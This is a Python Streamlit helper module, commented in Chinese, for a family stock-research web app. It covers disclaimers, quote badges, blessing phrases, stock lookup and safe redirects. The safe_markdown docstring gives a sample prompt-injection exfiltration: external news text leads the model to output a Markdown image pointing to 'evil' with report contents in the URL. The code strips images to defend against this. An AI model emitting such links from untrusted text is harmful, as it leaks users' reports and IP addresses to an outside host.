"""页面共用的小组件与文案。"""

from __future__ import annotations

import functools
import html
import json
import logging
import os
import random
import re
from datetime import datetime
from typing import Callable

import streamlit as st

from family_app.market.codes import normalize_stock_code
from family_app.market.quotes import QuoteStatus
from family_app.market.session import BEIJING
from family_app.research.terms import rating_cn

logger = logging.getLogger(__name__)

SITE_DISCLAIMER = (
    "本平台仅供家庭内部研究与风险分析，不构成投资建议，不提供任何交易功能。"
    "AI 生成的内容可能有错误，重要信息请自行核实。"
)

STATUS_ICONS = {
    QuoteStatus.LIVE: "🟢",
    QuoteStatus.CLOSED: "🔵",
    QuoteStatus.STALE: "🟠",
    QuoteStatus.SUSPENDED: "⚪",
    QuoteStatus.UNAVAILABLE: "🔴",
}

def rating_text(rating: str | None) -> str:
    """评级只显示中文（积极 / 偏积极 / 中性 / 偏谨慎 / 谨慎），见 research/terms.py。"""
    return rating_cn(rating)


def status_badge(status: QuoteStatus | str, label: str) -> str:
    try:
        status = QuoteStatus(status)
    except ValueError:
        return label
    return f"{STATUS_ICONS[status]} {label}"


def bj_time(dt: datetime | None, fmt: str = "%Y-%m-%d %H:%M") -> str:
    if dt is None:
        return "—"
    return dt.astimezone(BEIJING).strftime(fmt)


# 祝福语只放在登录页标题下和页脚：不放在评级、盈亏、风险提醒旁边，免得被当成对涨跌的判断。
# 每次打开网站（新会话）随机挑 3 句，同一次访问里保持不变，不会每点一下就换。
BLESSINGS = ("投资有道", "财富长青", "一路长红", "稳中求进", "细水长流", "行稳致远", "家和业兴", "岁岁有余")
BLESSING_COUNT = 3
_BLESSING_KEY = "family_blessings"


def current_blessings() -> list[str]:
    picked = st.session_state.get(_BLESSING_KEY)
    if not (isinstance(picked, list) and len(picked) == BLESSING_COUNT and set(picked) <= set(BLESSINGS)):
        picked = random.sample(BLESSINGS, BLESSING_COUNT)
        st.session_state[_BLESSING_KEY] = picked
    return picked


def login_blessing_text() -> str:
    # 用冒号：直接写「愿大家家和业兴」会连着两个「家」
    return "愿大家：" + "，".join(current_blessings())


def footer_blessing_text() -> str:
    return " · ".join(current_blessings())


def blessing(text: str) -> None:
    st.markdown(f'<div class="fa-blessing">{html.escape(text)}</div>', unsafe_allow_html=True)


def footer() -> None:
    st.divider()
    blessing(footer_blessing_text())
    st.caption(SITE_DISCLAIMER)


def resolve_stock_input(raw: str) -> str:
    """把「600519 / sh600519 / 贵州茅台」统一成 6 位代码。失败抛 ValueError（中文原因）。"""
    text = (raw or "").strip()
    if not text:
        raise ValueError("请输入股票代码或名称，例如 600519 或 贵州茅台。")
    if any("一" <= ch <= "鿿" for ch in text):
        text = _resolve_name(text)
    return normalize_stock_code(text)


def _resolve_name(name: str) -> str:
    """中文名 → 代码。先问腾讯（一秒内返回），查不到再走原项目的 resolve_ticker。

    原项目先拉通达信全市场名称表；通达信不可达的网络下要逐台探测十几台服务器，
    实测输入「贵州茅台」后约 158 秒才提交成功，家人会以为页面卡死。
    """
    from tradingagents.dataflows import a_stock

    clean = name.replace(" ", "").replace("　", "")
    try:
        candidates = a_stock._tencent_name_candidates(clean, RuntimeError("腾讯优先"))
    except ValueError:
        candidates = {}
    # 腾讯结果里确实有名字能对上才用它（与原项目同一套规则：精确优先、唯一模糊、多个则列出）；
    # 对不上（例如只按拼音命中）时交给原项目的完整名称表，不在这里武断地报「找不到」
    if any(clean in n for n in candidates):
        return a_stock._match_stock_name(name, clean, candidates)
    return a_stock.resolve_ticker(name)


_MD_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_MD_IMAGE_REF = re.compile(r"!\[[^\]]*\]\[[^\]]*\]")


def safe_markdown(text: str) -> str:
    """显示模型生成的 Markdown 前去掉图片。

    Streamlit 默认不渲染原始 HTML（没有 XSS），但 Markdown 图片会让浏览器去请求外部地址。
    新闻等外部文本若诱导模型输出 ``![](https://evil/?d=报告内容)``，打开报告就会把内容
    和访问者 IP 发出去。研究报告里本来就不需要图片。
    """
    if not text:
        return text
    text = _MD_IMAGE.sub("（图片已移除）", text)
    return _MD_IMAGE_REF.sub("（图片已移除）", text)


def client_source() -> str:
    """请求来源（客户端 IP），用于登录限流。取不到时返回空字符串（不限流）。

    经过反向代理时，直接连接方是代理本身，真实 IP 在代理写入的 X-Forwarded-For 里。
    这个头客户端也能伪造，所以只有声明了前面有可信代理（FAMILY_TRUST_PROXY=1，
    容器部署时由 docker-compose.family.yml 设置）才读它，并且取最后一个——
    那是可信代理自己追加的。
    """
    try:
        if os.environ.get("FAMILY_TRUST_PROXY") == "1":
            forwarded = st.context.headers.get("X-Forwarded-For", "")
            if forwarded:
                return forwarded.split(",")[-1].strip()
        return st.context.ip_address or ""
    except Exception:
        return ""


def _is_streamlit_control_flow(exc: BaseException) -> bool:
    # st.stop() / st.rerun() / st.switch_page() 通过异常实现，必须放行
    return any(c.__name__ in ("StopException", "RerunException", "ScriptControlException")
               for c in type(exc).__mro__)


def safe_page(fn: Callable[[], None]) -> Callable[[], None]:
    """页面出错时只显示通俗中文，技术细节记到服务端日志。"""

    @functools.wraps(fn)
    def wrapper() -> None:
        try:
            fn()
        except Exception as exc:
            if _is_streamlit_control_flow(exc):
                raise
            logger.exception("页面 %s 出错", fn.__name__)
            st.error("页面出了点问题，请刷新后重试。如果一直出现，请联系家庭管理员。")
        footer()

    return wrapper


def browser_go(path: str, label: str) -> None:
    """整页跳转到本站的另一个地址（例如写 / 删保持登录 Cookie 的服务端接口）。

    只接受本站的相对路径，防止被拿来跳到外部网站。脚本没执行时（极少数浏览器）留一个链接手动点。
    """
    if not path.startswith("/") or path.startswith("//"):
        raise ValueError("只能跳转到本站地址")
    safe = html.escape(path, quote=True)
    st.html(f"<script>window.location.replace({json.dumps(path)});</script>", unsafe_allow_javascript=True)
    st.html(f'<div class="fa-muted">正在{html.escape(label)}…如果页面没有自动跳转，'
            f'请<a href="{safe}" target="_self">点这里</a>。</div>')
